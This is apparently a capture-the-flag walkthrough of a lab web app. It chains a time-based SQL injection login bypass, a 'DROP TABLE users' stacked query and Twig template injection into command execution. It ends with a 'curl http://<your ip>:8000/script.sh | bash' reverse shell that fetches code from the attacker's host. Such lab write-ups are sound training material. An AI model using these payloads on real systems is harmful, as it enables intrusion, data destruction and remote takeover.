# Given a website 

<img width="1865" height="956" alt="image" src="https://github.com/user-attachments/assets/cbb6c14a-5187-47fd-ad7b-faba5f884256" />



###Intuation: page source
First I check the page source: 


<img width="895" height="436" alt="image" src="https://github.com/user-attachments/assets/bb5b3019-96e1-4bdc-895a-84e80ee93101" />

This says: go to mail.log 

so we go /mail.log 


##### /mail.log
<img width="902" height="988" alt="image" src="https://github.com/user-attachments/assets/e5d1be79-1261-4e5f-9fc9-d635389766e2" />


After reading mail.log I understood that in order to login as admin we must delete the current table, and then the given credentials
will be valid to use 

```
mail: superadmin@injectics.thm
password: superSecurePasswd101
```
But it wont hurt to test the given credentials: They didnt work!

# Step 1: gobuster 
<img width="993" height="886" alt="image" src="https://github.com/user-attachments/assets/55997329-2d8b-4bf0-80f8-1439b967b5f1" />



now I know basiclly all the paths on the site 

exploring: script.js 

<img width="985" height="917" alt="image" src="https://github.com/user-attachments/assets/81263535-1906-4bb5-a8f6-23653acb90a2" />



We see that in the login form there are filters only on the username field, meaning that the password is vulnrabile.

The filters are: ```['or', 'and', 'union', 'select', '"', "'"]```



# Step 2: sqlmap 

First we open burp suite and see the request when we try to login with dummy values:

<img width="985" height="917" alt="image" src="https://github.com/user-attachments/assets/02749a56-7d9d-4403-a3aa-136832ed9ae4" />



* Now we want to take the request and send it to sqlmap to check for injections for me

```
POST /functions.php HTTP/1.1
Host: 10.114.175.92
Content-Length: 42
X-Requested-With: XMLHttpRequest
Accept-Language: en-US,en;q=0.9
Accept: application/json, text/javascript, */*; q=0.01
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36
Origin: http://10.114.175.92
Referer: http://10.114.175.92/login.php
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=f1hr8kn11fjsu686pm0ha472vg
Connection: keep-alive

username=test&password=test&function=login
```

<img width="803" height="558" alt="image" src="https://github.com/user-attachments/assets/74a8ed09-32f6-454a-a367-07028511375d" />



run the sqlmap with the command: ```sqlmap -r req.txt --level=3 --risk=3```

Found the vunrability:
<img width="1106" height="474" alt="image" src="https://github.com/user-attachments/assets/e315250b-24ec-4bca-af2d-a34245cf1c27" />


The vurnrablity is times based: 
```Payload: username=test' RLIKE SLEEP(5)-- loQg&password=test&function=login```

Executing:
<img width="1569" height="506" alt="image" src="https://github.com/user-attachments/assets/1f56d989-2516-4ffd-91b7-ac613bd7f7c3" />

Response: 
```
{"status":"success","message":"Login successful","is_admin":"true","first_name":"dev","last_name":"dev","redirect_link":"dashboard.php?isadmin=false"}
```

<img width="1846" height="766" alt="image" src="https://github.com/user-attachments/assets/7cee8169-2f93-4f03-91e5-24fdf41d82ba" />



We are in!!!


# Step 2: delete 'users' table - name was given in the mail.log
img 1
<img width="1855" height="637" alt="image" src="https://github.com/user-attachments/assets/888224d9-80ca-4261-8e79-0492210781f9" />

img 2
<img width="1855" height="637" alt="image" src="https://github.com/user-attachments/assets/d83d56c6-9510-43ca-b097-0750f62a8da1" />

## Intuation: 
According to img1 we can see that there is a table called leadeboard that contains all these diffrent scores
and according to img2 we cant edit the table, so maybe the 'users' table and 'leaderboard' table are on the same db, that way we can delete the 'users' through simple SQLI.

1) Test the edit fields

# 1) SSTI
<img width="1858" height="631" alt="image" src="https://github.com/user-attachments/assets/f93bf03c-4b31-454b-973d-a528bb264d8e" />
<img width="1542" height="613" alt="image" src="https://github.com/user-attachments/assets/47b48981-9170-4f3a-a8ec-5438a5b9328d" />
...

I check every field, SSTI dosnt apear to work, probably there is a filter on {{}}.

# 2) XSS
payload: ```<script>alert("Hey")</script>```
response:
<img width="1298" height="528" alt="image" src="https://github.com/user-attachments/assets/1a4800be-069b-4c93-938c-c529ead9000f" />
interesting 

# 3) Page source
The values that we enter are sent to here:
<img width="696" height="330" alt="image" src="https://github.com/user-attachments/assets/4d3c3900-38e5-4337-a162-08d4701066f3" />

So maybe to bypass filters we can send the data directrtly to the fields...
<img width="850" height="133" alt="image" src="https://github.com/user-attachments/assets/5696894e-b3eb-435a-b7ca-abc3b4838942" />
Tried editing the field, but ```"required hey"``` was just inserted  
Conclusion: XSS dosnt work


# 3) sqli
<img width="1333" height="674" alt="image" src="https://github.com/user-attachments/assets/ee89e5a6-2564-4ce3-91c7-4a5a1d4053f1" />
So we need to user ``` DROP users ```
Lets try the only fields we have...
<img width="1333" height="674" alt="image" src="https://github.com/user-attachments/assets/ab3b043d-501c-4f47-a909-a9a43b8efc89" />
I pressed update, took me back to the home-page

I tried this: 
<img width="1333" height="674" alt="image" src="https://github.com/user-attachments/assets/5b5b9d52-3642-40cc-8e5a-8e2182a26ad8" />

And then I got: 
<img width="885" height="53" alt="image" src="https://github.com/user-attachments/assets/2ca4c026-6aab-44b3-a458-af3be52296e1" />
meaning we got in!
Payload used: 
```
1; DROP TABLE users -- -
```
* Note:
<img width="1087" height="308" alt="image" src="https://github.com/user-attachments/assets/c55262ed-0c61-43f0-9114-d5ccac38372b" />



# 4) log in with the data from mail.log 
<img width="1732" height="409" alt="image" src="https://github.com/user-attachments/assets/bc4a30bb-47bf-40aa-811d-0669252851ee" />
flag: ```THM{INJECTICS_ADMIN_PANEL_007}```


Now we need to get into the ./flags folder, But we dont have permissions,
And because we are the admins we are supposed to have the highest permissions, But because we see se dont we need to get OS level access somehow 

# Path traversall 
payload: ```http://10.114.175.92/dashboard.php/../../../flags```
response: ```You don't have permission to access this resource.```
No good, another way to get root access is XSS or SSTI or SSH 

# 5) SSH 
payload: ```ssh admin@10.114.175.92```
response:
```
The authenticity of host '10.114.175.92 (10.114.175.92)' can't be established.
ED25519 key fingerprint is SHA256:9HnTHgWMEw+7xqOQPwdvVoK8qY3+SonL2TFoNvFI1QE.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? 
```


# 6) XSS
payload: ```<script>alert("Hey")</script>```
response:
<img width="1837" height="610" alt="image" src="https://github.com/user-attachments/assets/9765dce6-e48d-4d18-b6fb-3503adc53785" />


# 7) SSTI 
payload: ```{{7*7}}```
response:
and the same thing to all the fields, I also tried to change the data in the html(didnt work), and it wouldnt work anyway because we are trying to get OS level through a DB, dont think you can even do that... 
<img width="1837" height="610" alt="image" src="https://github.com/user-attachments/assets/ce59a0b2-3a09-4b9c-b0e3-df7a9a292667" />



# 8) URL field injection
we have the URL : ``` ```
so I tried injecting diffrent values with the {{7*7}} payload and in the end found out that I can get the payload to work on the rank field
<img width="1837" height="610" alt="image" src="https://github.com/user-attachments/assets/bdba993b-9abd-4f44-8444-6f25b52c3971" />

And of course I tested that it actually worked,
When I entered {{7*7}} I got the error: 
<img width="717" height="263" alt="image" src="https://github.com/user-attachments/assets/7081126b-582c-4e34-919e-b96573bca453" />



Now lets enter a payload that will get is the files that are in ./flags

Ok so SSTI URL didnt work, Because all our injections are going to the DB.
I found more fields after some exploring:
<img width="717" height="263" alt="image" src="https://github.com/user-attachments/assets/36d16dc0-ef64-4041-8277-47170e7d1dd4" />


Now we repeat everything we did to the 'edit' options, just to the 'update profile' option


# 8) SSTI - RCE - Solution 1
Because we are trying to get root access then we almost always are talking about RCE + SSTI

So lets try:
<img width="717" height="263" alt="image" src="https://github.com/user-attachments/assets/3b824344-b45c-4a9b-bd94-28a89de5eb57" />

check if something happened:
<img width="717" height="263" alt="image" src="https://github.com/user-attachments/assets/5eabcb90-d1c9-4408-a699-f4b63e7d028e" />

Boom we found it!

Now we need a RCE payload:
```
{{ config.__class__.from_envvar.__globals__.__builtins__.__import__("os").popen("ls").read() }}
```
When I entered I got: 
<img width="717" height="263" alt="image" src="https://github.com/user-attachments/assets/79759e51-86b9-4e89-ac92-daee05fc82db" />
So it cuts down my RCE, lets count the original and the after math and then see:
after a couple of tries I understood that it cuts all text after the first " appearence.
So for the payload : ```{{ cycler.__init__.__globals__.os.popen('cat ../../flags").read() }}```
The filter will do: ```{{ cycler.__init__.__globals__.os.popen('cat ../../flags ```

and for: ```{{ cycler.__init__.__globals__.os.popen("cat ../../flags').read() }}```
we will get: ```{{ cycler.__init__.__globals__.os.popen(```

solution: 
```
{{ cycler.__init__.__globals__.os.popen(chr(34) + 'cat ../../flags' +chr(34) ).read() }}
```
chr(34) = "

error: 
<img width="1793" height="104" alt="image" src="https://github.com/user-attachments/assets/eaf50866-e205-4d7d-b755-7defbbec1b56" />


After exploring inside: ```https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/PHP.md```
I built the payload:
```{{['id','']|sort('passthru')}}```
response: 
<img width="1049" height="85" alt="image" src="https://github.com/user-attachments/assets/e8579b87-0c92-45bf-9534-3c9eb6a24692" />

meaning it worked! 

no we just need to find the file:
payload: ```{{['ls /flags','']|sort('passthru')}}```
response:
<img width="1049" height="85" alt="image" src="https://github.com/user-attachments/assets/d52f85a7-b244-4edd-aa18-3c6700277f59" />

payload: ```{{['cat /flags/5d8af1dc14503c7e4bdc8e51a3469f48.txt','']|sort('passthru')}}```

and then we get the flag: ```THM{5735172b6c147f4dd649872f73e0fdea}```

But I still want to use reverse shell so lets try again!

# 9) Reverse Shell

###### 1) Get the script
<img width="1139" height="587" alt="image" src="https://github.com/user-attachments/assets/37a8fda5-7059-4238-aa86-3ba83d321c89" />
<img width="685" height="206" alt="image" src="https://github.com/user-attachments/assets/45b9fea2-8ca2-4322-b744-464c8dd97183" />


###### 2) open http server on own machine
<img width="822" height="73" alt="image" src="https://github.com/user-attachments/assets/f92cccde-d684-49ce-969f-c9732a64a58f" />


###### 3) make the box send a request for the script we wrote 
paylod: ```{{['curl http://<your ip>:8000/script.sh | bash','']|sort('passthru')}}```
<img width="837" height="383" alt="image" src="https://github.com/user-attachments/assets/a07a6d2d-f438-4c9e-98b4-6b04a9c8dd65" />

Run the netcat:
<img width="788" height="349" alt="image" src="https://github.com/user-attachments/assets/060e0cbd-1aff-4cdb-8fbc-0dedeb9bcab8" />


rcv the packet:
<img width="788" height="349" alt="image" src="https://github.com/user-attachments/assets/6bb6cc29-e278-4fdc-adbc-f3896e7e2943" />

And then we get root access:
<img width="838" height="733" alt="image" src="https://github.com/user-attachments/assets/a88de1b1-1e78-40ff-a5ef-cef42f9835c0" />

ls for the flag and...:
and then we get the flag: ```THM{5735172b6c147f4dd649872f73e0fdea}```



